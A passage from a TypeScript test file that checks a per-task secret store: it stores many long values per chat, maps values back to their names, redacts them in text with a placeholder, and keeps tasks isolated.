    '.secrets.json',
    'Not A Name.txt',
    'a',
    'b',
    'b-2',
    'folder',
    'late',
    'link',
  ])
})

test('the values of many long secrets are not all remembered at once, and are right when they are read again', () => {
  const secrets = new TaskSecrets(join(temporaryFolder(), 'secrets'))
  const [first, second] = [randomUUID(), randomUUID()]
  // More letters in each task than the engine remembers of all tasks together.
  const value = (chat: string, n: number) => `${chat}-${n}-${'k7Q2'.repeat(15_000)}`
  for (const chat of [first, second]) {
    for (let n = 0; n < 70; n++) secrets.keep(chat, { name: 'key', value: value(chat, n), note: '', by: 'user' })
  }
  for (const chat of [first, second, first]) {
    expect(secrets.nameOf(chat, value(chat, 0))).toBe('key')
    expect(secrets.nameOf(chat, value(chat, 69))).toBe('key-70')
    expect(secrets.known(chat).hide(`use ${value(chat, 1)} now`)).toBe('use 🔑 key-2 (hidden) now')
    expect(secrets.values(chat)).toHaveLength(70)
  }
  // Only of its own task, also after the other one was read.
  expect(secrets.nameOf(first, value(second, 0))).toBeNull()
})
